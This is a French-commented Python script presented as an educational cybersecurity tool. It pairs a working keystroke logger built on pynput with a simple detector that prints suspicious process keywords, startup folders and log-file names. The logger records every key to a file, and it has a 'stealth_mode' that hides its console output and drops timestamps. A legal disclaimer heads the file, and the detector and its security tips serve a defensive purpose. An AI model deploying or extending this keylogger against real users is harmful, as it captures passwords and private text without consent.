"""
AVERTISSEMENT DE SÉCURITÉ ET LÉGAL
===================================
Ce code est à usage ÉDUCATIF uniquement.
L'utilisation de keyloggers sans consentement est ILLÉGALE dans la plupart des pays.
Utilisez uniquement sur vos propres systèmes pour apprendre.
Le non-respect de ces avertissements peut entraîner des poursuites judiciaires.
"""
# Importation de la bibliothèque pynput pour capturer les événements clavier
from pynput import keyboard
# Importation du module logging pour enregistrer les frappes dans un fichier
import logging
# Importation du module os pour les opérations système (fichiers, etc.)
import os
# Importation de datetime pour horodater les événements
from datetime import datetime
# Importation de threading pour exécuter des tâches en parallèle
import threading
# Importation de time pour gérer les délais
import time

# Classe principale du keylogger éducatif
class EducationalKeylogger:
    """Keylogger éducatif avec fonctionnalités de détection"""
    
    # Constructeur qui initialise le keylogger
    def __init__(self, log_file="keylog.txt", stealth_mode=False):
        # Nom du fichier où seront enregistrées les frappes
        self.log_file = log_file
        # Mode furtif : si False, affiche tout (mode éducatif)
        self.stealth_mode = stealth_mode
        # Indicateur pour savoir si le keylogger est actif
        self.is_running = False
        # Référence vers le listener de clavier (sera initialisé plus tard)
        self.listener = None
        
        # Configuration du système de logging
        if not stealth_mode:
            # Mode éducatif : logging visible avec horodatage complet
            logging.basicConfig(
                filename=log_file,                    # Fichier de sortie
                level=logging.INFO,                   # Niveau de log
                format='%(asctime)s - %(message)s'    # Format avec date et heure
            )
        else:
            # Mode furtif (pour démonstration) : pas d'horodatage visible
            logging.basicConfig(
                filename=log_file,                    # Fichier de sortie
                level=logging.INFO,                   # Niveau de log
                format='%(message)s'                  # Format simple sans date
            )
        
        # Stocke le nom de la fenêtre active (non utilisé dans cette version)
        self.current_window = ""
        # Buffer pour accumuler les touches avant de les écrire
        self.buffer = []
        # Taille maximale du buffer avant écriture automatique
        self.max_buffer_size = 50
    
    # Fonction callback appelée à chaque touche pressée
    def on_press(self, key):
        """Callback quand une touche est pressée"""
        try:
            # Vérifie si la touche a un attribut 'char' et si ce n'est pas None
            # Les touches normales (a, b, 1, 2, etc.) ont un attribut 'char'
            if hasattr(key, 'char') and key.char is not None:
                # Ajoute le caractère au buffer
                self.buffer.append(key.char)
                # Si pas en mode furtif, affiche la touche dans le terminal
                if not self.stealth_mode:
                    print(f"Touche pressée: {key.char}")
            else:
                # Touche spéciale (Enter, Shift, Ctrl, etc.)
                # Récupère le nom de la touche et enlève le préfixe "Key."
                key_name = str(key).replace('Key.', '')
                # Ajoute la touche spéciale au buffer entre crochets
                self.buffer.append(f'[{key_name}]')
                # Affiche la touche spéciale si pas en mode furtif
                if not self.stealth_mode:
                    print(f"Touche spéciale: {key_name}")
            
            # Si le buffer atteint la taille maximale
            if len(self.buffer) >= self.max_buffer_size:
                # Vide le buffer en écrivant son contenu dans le fichier
                self.flush_buffer()
                
        # Capture toute exception pour éviter que le keylogger ne crash
        except Exception as e:
            # Affiche l'erreur uniquement si pas en mode furtif
            if not self.stealth_mode:
                print(f"Erreur: {e}")
    
    # Méthode qui écrit le contenu du buffer dans le fichier de log
    def flush_buffer(self):
        """Écrit le buffer dans le fichier"""
        # Vérifie que le buffer n'est pas vide
        if self.buffer:
            # Concatène tous les éléments du buffer en une seule chaîne
            log_entry = ''.join(self.buffer)
            # Écrit la chaîne dans le fichier de log via le système logging
            logging.info(log_entry)
            # Vide le buffer pour les prochaines frappes
            self.buffer = []
    
    # Méthode qui démarre le keylogger
    def start(self, duration=None):
        """Démarre le keylogger"""
        # Vérifie si le keylogger n'est pas déjà en cours d'exécution
        if self.is_running:
            print("Le keylogger est déjà en cours d'exécution!")
            return
        
        # Marque le keylogger comme actif
        self.is_running = True
        
        # Si pas en mode furtif, affiche un banner d'information
        if not self.stealth_mode:
            print(f"\n{'='*50}")
            print("KEYLOGGER ÉDUCATIF - MODE VISIBLE")
            print(f"{'='*50}")
            print(f"Fichier de log: {self.log_file}")
            # Si une durée est spécifiée, l'affiche
            if duration:
                print(f"Durée: {duration} secondes")
            print("Appuyez sur ESC pour arrêter")
            print(f"{'='*50}\n")
        
        # Crée un listener de clavier qui appelle on_press à chaque touche
        self.listener = keyboard.Listener(on_press=self.on_press)
        # Démarre le listener dans un thread séparé
        self.listener.start()
        
        # Si une durée est spécifiée
        if duration:
            # Crée un timer qui appellera self.stop après 'duration' secondes
            timer = threading.Timer(duration, self.stop)
            # Démarre le timer
            timer.start()
    
    # Méthode qui arrête le keylogger
    def stop(self):
        """Arrête le keylogger"""
        # Vérifie que le keylogger est bien en cours d'exécution
        if not self.is_running:
            return
        
        # Marque le keylogger comme inactif
        self.is_running = False
        # Vide le buffer une dernière fois pour ne rien perdre
        self.flush_buffer()
        
        # Si le listener existe
        if self.listener:
            # Arrête le listener de clavier
            self.listener.stop()
        
        # Si pas en mode furtif, affiche un message d'arrêt
        if not self.stealth_mode:
            print("\n[*] Keylogger arrêté")
            print(f"[*] Logs sauvegardés dans: {self.log_file}")


# Classe pour détecter les keyloggers
class KeyloggerDetector:
    """Détecteur de keyloggers basiques"""
    
    # Méthode statique pour détecter les processus suspects
    @staticmethod
    def detect_suspicious_processes():
        """Détecte les processus suspects (simulation basique)"""
        print("\n[*] Recherche de processus suspects...")
        # Liste de mots-clés qui pourraient indiquer un keylogger
        suspicious_names = [
            'keylog', 'hook', 'capture', 'monitor',
            'spy', 'stealth', 'hidden', 'recorder'
        ]
        
        # Note : cette partie nécessiterait la bibliothèque psutil pour fonctionner réellement
        # psutil permet de lister et analyser les processus système
        print("    [i] Conseil: Utilisez psutil pour scanner les processus réels")
        print("    [i] Recherchez des processus avec des noms suspects")
        print(f"    [i] Mots-clés suspects: {', '.join(suspicious_names)}")
        
        # Retourne une liste vide (implémentation basique)
        return []
    
    # Méthode statique pour vérifier les programmes au démarrage
    @staticmethod
    def check_startup_programs():
        """Vérifie les programmes au démarrage"""
        print("\n[*] Vérification des programmes au démarrage...")
        
        # Vérifie le système d'exploitation
        if os.name == 'nt':  # Windows
            # Liste des dossiers de démarrage sur Windows
            startup_paths = [
                # Démarrage utilisateur actuel
                os.path.expandvars(r'%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup'),
                # Démarrage pour tous les utilisateurs
                r'C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup'
            ]
            print(f"    [i] Chemins à vérifier sur Windows:")
            # Affiche chaque chemin
            for path in startup_paths:
                print(f"        - {path}")
        else:  # Linux/Mac
            # Liste des dossiers de démarrage sur Unix
            startup_paths = [
                '~/.config/autostart/',          # Linux autostart
                '/etc/init.d/',                  # Scripts de démarrage Linux
                '~/Library/LaunchAgents/'        # LaunchAgents macOS
            ]
            print(f"    [i] Chemins à vérifier sur Unix:")
            # Affiche chaque chemin
            for path in startup_paths:
                print(f"        - {path}")
    
    # Méthode statique pour rechercher des fichiers de log suspects
    @staticmethod
    def check_suspicious_files():
        """Recherche de fichiers de log suspects"""
        print("\n[*] Recherche de fichiers de log suspects...")
        
        # Extensions de fichiers suspects
        suspicious_extensions = ['.log', '.txt', '.dat']
        # Mots-clés suspects dans les noms de fichiers
        suspicious_names = ['keylog', 'log', 'capture', 'keys']
        
        # Récupère le répertoire de travail actuel
        current_dir = os.getcwd()
        # Liste pour stocker les fichiers suspects trouvés
        suspicious_files = []
        
        # Parcourt tous les fichiers du répertoire actuel
        for file in os.listdir(current_dir):
            # Vérifie que c'est bien un fichier (pas un dossier)
            if os.path.isfile(file):
                # Vérifie si le nom du fichier contient un mot-clé suspect
                for name in suspicious_names:
                    # Recherche insensible à la casse
                    if name in file.lower():
                        # Ajoute le fichier à la liste des suspects
                        suspicious_files.append(file)
                        # Affiche une alerte
                        print(f"    [!] Fichier suspect trouvé: {file}")
        
        # Si aucun fichier suspect n'a été trouvé
        if not suspicious_files:
            print("    [+] Aucun fichier suspect trouvé dans le répertoire actuel")
        
        # Retourne la liste des fichiers suspects
        return suspicious_files
    
    # Méthode statique qui lance un scan complet
    @staticmethod
    def run_full_scan():
        """Lance un scan complet"""
        # Affiche un en-tête
        print(f"\n{'='*60}")
        print("DÉTECTEUR DE KEYLOGGERS - SCAN COMPLET")
        print(f"{'='*60}")
        
        # Exécute chaque méthode de détection
        KeyloggerDetector.detect_suspicious_processes()
        KeyloggerDetector.check_startup_programs()
        files = KeyloggerDetector.check_suspicious_files()
        
        # Affiche des recommandations de sécurité
        print(f"\n{'='*60}")
        print("RECOMMANDATIONS DE SÉCURITÉ")
        print(f"{'='*60}")
        print("1. Utilisez un antivirus à jour")
        print("2. Vérifiez régulièrement les processus en cours")
        print("3. Scannez les programmes au démarrage")
        print("4. Utilisez un pare-feu")
        print("5. Méfiez-vous des logiciels non vérifiés")
        print("6. Gardez votre système à jour")


# Point d'entrée du programme
if __name__ == "__main__":
    # Affiche le titre
    print("OUTIL ÉDUCATIF DE CYBERSÉCURITÉ")
    print("="*60)
    # Affiche le menu des options
    print("\nChoisissez une option:")
    print("1. Démarrer le keylogger éducatif (10 secondes)")
    print("2. Lancer le détecteur de keyloggers")
    print("3. Les deux (démo complète)")
    
    # Demande à l'utilisateur de choisir une option
    # strip() enlève les espaces blancs avant/après
    choice = input("\nVotre choix (1/2/3): ").strip()
    
    # Option 1 : Démonstration du keylogger seul
    if choice == "1":
        # Affiche un avertissement
        print("\n[!] ATTENTION: Ceci est une démonstration éducative")
        print("[!] Le keylogger sera visible et s'arrêtera après 10 secondes")
        # Attend que l'utilisateur appuie sur Entrée
        input("Appuyez sur ENTRÉE pour continuer...")
        
        # Crée une instance du keylogger en mode visible
        keylogger = EducationalKeylogger(log_file="demo_keylog.txt", stealth_mode=False)
        # Démarre le keylogger pour 10 secondes
        keylogger.start(duration=10)
        
        # Attend 11 secondes (10 secondes de keylogger + 1 seconde de marge)
        time.sleep(11)
        
        # Vérifie si le fichier de log a été créé
        if os.path.exists("demo_keylog.txt"):
            # Affiche le contenu capturé
            print("\n[*] Contenu capturé:")
            # Ouvre le fichier en mode lecture
            with open("demo_keylog.txt", 'r') as f:
                # Lit et affiche tout le contenu
                print(f.read())
    
    # Option 2 : Démonstration du détecteur seul
    elif choice == "2":
        # Crée une instance du détecteur
        detector = KeyloggerDetector()
        # Lance le scan complet
        detector.run_full_scan()
    
    # Option 3 : Démonstration complète (keylogger + détecteur)
    elif choice == "3":
        # Phase 1 : démonstration du keylogger
        print("\n=== PHASE 1: DÉMONSTRATION DU KEYLOGGER ===")
        keylogger = EducationalKeylogger(log_file="demo_keylog.txt", stealth_mode=False)
        keylogger.start(duration=10)
        # Attend que le keylogger se termine
        time.sleep(11)
        
        # Phase 2 : détection avec le détecteur
        print("\n=== PHASE 2: DÉTECTION ===")
        detector = KeyloggerDetector()
        detector.run_full_scan()
    
    # Choix invalide
    else:
        print("Choix invalide!")